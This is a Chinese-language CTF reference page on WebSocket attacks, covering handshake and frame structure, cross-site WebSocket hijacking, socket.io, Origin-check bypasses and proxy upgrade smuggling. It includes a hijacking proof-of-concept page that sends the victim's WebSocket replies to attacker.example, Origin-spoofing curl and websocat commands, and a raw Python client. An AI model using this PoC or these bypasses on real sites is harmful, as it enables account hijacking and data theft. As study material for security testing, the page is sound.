---
title: CTF Web - WebSocket 协议、CSWSH 与升级面攻击
categories: ["web"]
topics:
  - RFC 6455 握手
  - WebSocket 帧与掩码
  - CSWSH
  - Origin 校验绕过
  - socket.io / Engine.IO
  - 反向代理 Upgrade
  - WebSocket 走私
signals:
  - "Upgrade: websocket"
  - "Sec-WebSocket-Key"
  - "Sec-WebSocket-Accept"
  - "101 Switching Protocols"
  - "ws:// 或 wss://"
  - "/socket.io/"
load_when: 目标使用 WebSocket、socket.io，或需要通过升级握手做绕过/越权/CSRF 时加载。
---
# WebSocket 协议、CSWSH 与升级面攻击

> **适用版本**: RFC 6455；socket.io 2.x–4.x（Engine.IO 3/4）；nginx 1.3.13+；Burp Suite 2023+；websocat 1.x
> **最后更新**: 2026-11-29
> **覆盖**: 握手与帧结构、握手后鉴权缺口、CSWSH、socket.io/Engine.IO、代理与升级走私、CTF 利用流程
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 响应行是 `101 Switching Protocols`，同时带 `Upgrade: websocket` 与 `Connection: Upgrade`。
- 前端源码出现 `new WebSocket(`、`io(`、`socket.io`、`reconnecting-websocket`，或路径 `/ws`、`/websocket`、`/chat`、`/notifications`。
- 请求中出现 `Sec-WebSocket-Key`、`Sec-WebSocket-Version: 13`，或 socket.io 的 `/socket.io/?EIO=4&transport=websocket`。
- 浏览器开发者工具 WS 面板 / Burp「WebSockets history」已有帧记录，但 HTTP 代理里看不到普通请求体。
- 后端 502/400 只发生在带 `Upgrade` 的路径上，普通 GET 同路径却返回 200/401。

### 5 分钟检查清单

```bash
# 1) 直接观察握手：是否 101，Accept 是否合法，Cookie 是否必需
curl -i -N --http1.1 --max-time 3 \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' \
  -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  http://target.example/ws

# 2) 计算期望的 Sec-WebSocket-Accept，排除中间盒伪造
python3 -c "import base64,hashlib;print(base64.b64encode(hashlib.sha1(b'dGhlIHNhbXBsZSBub25jZQ==258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest()).decode())"

# 3) 用真正的 WS 客户端建连并交互
websocat -v -H 'Origin: https://evil.example' ws://target.example/ws

# 4) 对比带/不带 Cookie、正常 Origin / null / 子域 Origin
curl -s -i --max-time 3 -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: x' \
  -H 'Origin: https://evil.example' --cookie 'session=...' http://target.example/ws

# 5) 若是 socket.io，先看 HTTP 轮询握手（很多题被 WS 挡掉但轮询可用）
curl -s 'http://target.example/socket.io/?EIO=4&transport=polling'
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 不带 Cookie 仍返回 101 | 握手层不鉴权，身份可能由首帧/URL 参数决定，优先测 CSWSH/越权 |
| 101 后首帧返回 `{"error":"unauthorized"}` | 应用层鉴权在消息协议内，仍需测 Origin 与消息内 user/room 字段 |
| 仅恶意 Origin 返回 403，`Origin: null` 或缺失返回 101 | 黑名单/后缀匹配可绕，试 null、子域、缺失 Origin（非浏览器客户端） |
| `/ws` 返回 200 HTML | Upgrade 未被后端处理；该路径可能是普通 HTTP 接口，也可能前端有降级逻辑 |
| 502/400 且响应来自 nginx/CDN | 代理未透传 `Upgrade`/`Connection`，需直连后端或按代理规则重建请求 |
| `Sec-WebSocket-Accept` 与计算值不符 | 非标准实现或中间盒改写，后续帧解析不可假设标准 RFC 6455 |

## 核心知识点

### 1. 握手字段与鉴权边界

RFC 6455 的握手就是一个 HTTP/1.1 GET，客户端请求头必须含：

```http
GET /chat HTTP/1.1
Host: target.example
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Cookie: session=...
Origin: https://target.example
```

服务端返回 101，带 `Sec-WebSocket-Accept = base64(SHA1(key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"))`；Key 只是防缓存 nonce，**不是认证凭据**。`Sec-WebSocket-Protocol` 由客户端提议、服务端只能选一个；`Sec-WebSocket-Extensions` 同理。

关键点：101 后没有同源策略、没有 CORS、没有新的鉴权步骤；握手中的 Cookie、mTLS、IP 就是环境凭据，CSRF 问题原样适用。浏览器自动带 `Origin`，非浏览器客户端可伪造或省略。

### 2. 帧结构与掩码

| 字节 | 位 | 含义 |
| --- | --- | --- |
| byte0 | b7 | FIN（1 表示最后一帧） |
| byte0 | b6–b4 | RSV1–RSV3，扩展占用，未协商时必须为 0 |
| byte0 | b3–b0 | opcode |
| byte1 | b7 | MASK，客户端→服务端必须为 1 |
| byte1 | b6–b0 | payload 长度（0–125）；126 表示后接 2 字节 16 位；127 表示后接 8 字节 64 位 |

opcode：`0x0` continuation、`0x1` text（UTF-8）、`0x2` binary、`0x8` close、`0x9` ping、`0xA` pong。控制帧不超过 125 字节、不可分片，ping 回同 payload pong。客户端帧必须带 4 字节 masking key，`payload[i] ^= key[i % 4]`；服务端帧不掩码。分片由首帧 `FIN=0` + 非 0 opcode、末帧 `FIN=1` 表示。

### 3. CSWSH：条件与影响

跨站 WebSocket 劫持（CSWSH）成立条件：握手只靠 Cookie 会话；Cookie `SameSite=None`（否则跨站请求不带）；服务端不校验 `Origin` 或校验可绕；攻击者能诱导受害者访问恶意页面。浏览器的 WebSocket API 不允许自定义任意请求头，所以若鉴权依赖 `Authorization` 头且没有 Cookie 回退，浏览器场景通常打不通；但命令行/SSRF 场景可以。

影响是双向的：攻击页面能向目标 WS 发送任意消息，也能读取所有回包。常见危害包括读取受害者资料/订单、以受害者身份执行操作、加入私有 room、触发仅登录用户可用的命令通道。

### 4. socket.io 与 Engine.IO

socket.io 默认挂载 `/socket.io/`，Engine.IO 先做 HTTP 握手再升级：

| Engine.IO 包 | 含义 |
| --- | --- |
| `0` | open，body 形如 `{"sid":"...","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":20000}` |
| `2` / `3` | ping / pong |
| `4` | message（内部再套 socket.io 包） |
| `5` | upgrade |

socket.io 包类型：`0` CONNECT、`1` DISCONNECT、`2` EVENT、`3` ACK、`4` ERROR、`5` BINARY_EVENT、`6` BINARY_ACK。事件帧形如 `42["event",{"k":"v"}]`，带 namespace 为 `42/admin,["event",...]`。WS 被阻断时可降级 `transport=polling`，此时是普通 XHR，CORS/凭据规则生效。

### 5. 反向代理、CDN 与升级走私

nginx 必须显式转发逐跳头，否则后端只看到普通 GET：

```nginx
location /chat/ {
    proxy_pass http://backend;
    proxy_http_version 1.1;
    proxy_set_header Upgrade $http_upgrade;
    proxy_set_header Connection "upgrade";
    proxy_read_timeout 3600s;
}
```

默认 60 秒无数据就断，长连接需调 `proxy_read_timeout` 或靠 ping 保活。CDN/WAF 常终结 TLS 并检查握手，但往往不解析 WS 帧内容；`Sec-WebSocket-*` 头被改写、`Origin` 被覆盖都会改变判定结果。

HTTP/2 下 WebSocket 走 RFC 8441 的扩展 CONNECT（`:protocol: websocket`），HTTP/1.1 代理与 h2 代理的行为差异可能造成路径/头处理不一致。升级走私的假设是：前端代理把 `Upgrade` 当普通请求转发，后端 101 后仍按 HTTP 读取剩余字节，或代理在 101 后继续复用连接解析下一请求。可尝试同时带 `Content-Length` 与 `Connection: keep-alive, Upgrade`，观察 101 之后的字节是否被当作新请求；**该方向依赖具体代理实现，属需实测/仅推测**，不要作为默认解法。

## 攻击链与解题流程

### Step 1：发现通道并确认是否真的用 WS

先枚举路径与前端代码，再发握手：抓取前端里的 `ws://`、`wss://`、`/socket.io` 与 `new WebSocket(...)`，再用带 `Upgrade: websocket` 的请求看是否返回 101；不要一看到 `/ws` 就认定协议。

失败分支：返回 200/302 说明没升级；返回 403 但带 Cookie 是 101，说明鉴权只看 Cookie。

### Step 2：判定鉴权发生在哪一层

分别测四种组合：无 Cookie 无 Origin、无 Cookie 带恶意 Origin、有 Cookie 恶意 Origin、有 Cookie `Origin: null`。再连上后发一条无害消息（如 `{"action":"ping"}` 或 `42["ping"]`），看是否要求首帧 token。

用不读帧的最小客户端（工具节的 Python 客户端即可）重复上述四种组合，确认差异只来自 Cookie/Origin，而不是随机失败。

失败分支：返回 401/403 说明 Origin 或 Cookie 被校验；此时转向同站 XSS、子域接管、`Origin: null` 或非浏览器路径。

### Step 3：构造 CSWSH PoC

前提：受害者已登录、Cookie 为 `SameSite=None`、目标 Origin 校验缺失或可绕。把下面的 HTML 放到攻击者域，诱导受害者打开；`wss://` 页面不能用 `ws://`（混合内容被拦）。

```html
<!doctype html>
<script>
const TARGET = 'wss://target.example/ws';
const ws = new WebSocket(TARGET);
ws.onopen = () => ws.send(JSON.stringify({action: 'profile'}));
ws.onmessage = e => { new Image().src = 'https://attacker.example/c?d=' + encodeURIComponent(e.data); };
</script>
```

失败分支：`onerror` 立即触发通常是 Origin 被拒；能连上但回包为空说明消息格式/命名空间不对，回 Burp WebSockets history 抄真实帧。

### Step 4：枚举消息协议并越权

从历史帧提取动作名、参数名、room/user 字段，逐个替换成受害者/管理员标识。若服务端只在握手时查角色，升级后改 `role`/`room` 字段往往直接生效。

```json
{"action":"join","room":"admin"}
{"action":"get","user_id":1}
```

失败分支：服务端按连接建立时的会话快照鉴权，则需在握手前替换会话，或找第二个注入点。若 WS 被代理阻断，改用 socket.io 轮询；若怀疑代理不一致，见「变体」中的升级走私。

## 常见变体与绕过

- **Origin 为 null**：sandbox iframe 里的脚本发起 WS，Origin 头为 `null`；部分实现把 null 当作合法/同源。需在目标浏览器实测。
- **后缀/子串白名单**：`https://target.example.evil.example`、`https://evil-target.example`；先看比较 host 还是完整 Origin。
- **缺失 Origin 即放行**：非浏览器客户端天然不发 Origin，很多库默认只对带 Origin 的请求做检查。
- **子协议/参数夹带**：把 CSRF token 放进 `Sec-WebSocket-Protocol` 或 URL query；若 token 可预测/可重用，跨站仍可打。
- **同站子域 XSS**：`SameSite=Lax/Strict` 下跨站不带 Cookie，但同站子域可发起同站请求，绕过 SameSite。
- **socket.io 命名空间**：`/admin` 等 namespace 可能只在 HTTP 握手时做权限判断，连接后事件仍可用。
- **降级轮询**：WS 被禁时 `transport=polling` 常仍开放，且 CORS 配置比 WS 更宽松。

## 工具与脚本模板

### Python：握手 + 带掩码文本帧

```python
import socket, base64, hashlib, os, struct

def handshake(host, path="/ws", origin="https://evil.example", cookie=""):
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
           f"Sec-WebSocket-Version: 13\r\nOrigin: {origin}\r\n")
    if cookie:
        req += f"Cookie: {cookie}\r\n"
    s = socket.create_connection((host.split(":")[0], int(host.split(":")[1]) if ":" in host else 80), timeout=5)
    s.sendall((req + "\r\n").encode())
    resp = s.recv(4096).decode(errors="replace")
    assert "101" in resp.split("\r\n")[0], resp
    acc = [l.split(":", 1)[1].strip() for l in resp.split("\r\n") if l.lower().startswith("sec-websocket-accept")]
    want = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()).decode()
    assert acc and acc[0] == want, (acc, want)
    return s

def send_text(s, data):
    payload = data.encode()
    head = bytes([0x81])
    if len(payload) < 126:
        head += bytes([0x80 | len(payload)])
    elif len(payload) < 65536:
        head += bytes([0x80 | 126]) + struct.pack(">H", len(payload))
    else:
        head += bytes([0x80 | 127]) + struct.pack(">Q", len(payload))
    key = os.urandom(4)
    masked = bytes(b ^ key[i % 4] for i, b in enumerate(payload))
    s.sendall(head + key + masked)

s = handshake("target.example")
send_text(s, '{"action":"profile"}')
print(s.recv(65535).decode(errors="replace"))
```

### websocat

```bash
websocat -v ws://target.example/ws
websocat -v -H 'Origin: https://evil.example' -H 'Cookie: session=...' ws://target.example/ws
```

### Burp

- `Proxy → WebSockets history` 查看完整帧与握手；右键可「Send to Repeater」回放单帧。
- 改 `Origin` 重放握手仍 101，说明校验在应用层；403 才是网关层校验。注意部分版本重放会复用旧连接语义。

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 只验证到 101 就认为可利用 | 用 websocat 发一帧并读到应用回包，才算通道可用 |
| 把 `Sec-WebSocket-Key` 当认证 | 换任意随机 key 仍 101，说明它只是 nonce |
| curl 能显示 101 就以为 curl 能读帧 | curl 不实现 WS 帧解析；读帧要用 websocat/raw socket/Python |
| 跨站不回包就断定不能 CSWSH | 先看 DevTools 是否带 Cookie；`SameSite=Lax` 会静默丢弃 |
| Origin 校验通过就以为安全 | 非浏览器客户端可省略 Origin；服务端可能对缺失 Origin 放行 |
| Burp Repeater 打不开 101 | 用 WebSockets history 或 websocat，Repeater 适合握手的 HTTP 部分 |
| socket.io 轮询与 WS 是两套会话 | 对比 `sid` 与 Cookie；升级后 `sid` 应延续，若变了说明配置异常 |

## 进阶方向

- `permessage-deflate` 压缩与帧级模糊测试：分片/RSV/长度字段可绕过只解析完整消息的检测。
- socket.io 的 namespace、room、adapter 与 Redis 适配器带来的跨实例越权。
- HTTP/2 相关降级与连接合并见 knowledge/web-http2-desync.md。

## 参考来源

- [RFC 6455: The WebSocket Protocol](https://www.rfc-editor.org/rfc/rfc6455) — 访问于 2026-11-29
- [RFC 8441: Bootstrapping WebSockets with HTTP/2](https://www.rfc-editor.org/rfc/rfc8441) — 访问于 2026-11-29
- [MDN: Writing WebSocket servers](https://developer.mozilla.org/en-US/docs/Web/API/WebSockets_API/Writing_WebSocket_servers) — 访问于 2026-11-29
- [MDN: WebSocket API](https://developer.mozilla.org/en-US/docs/Web/API/WebSocket) — 访问于 2026-11-29
- [PortSwigger: Cross-site WebSocket hijacking](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking) — 访问于 2026-11-29
- [nginx: WebSocket proxying](https://nginx.org/en/docs/http/websocket.html) — 访问于 2026-11-29
- [vi/websocat](https://github.com/vi/websocat) — 访问于 2026-11-29
- [socket.io v4 documentation](https://socket.io/docs/v4/) — 访问于 2026-11-29
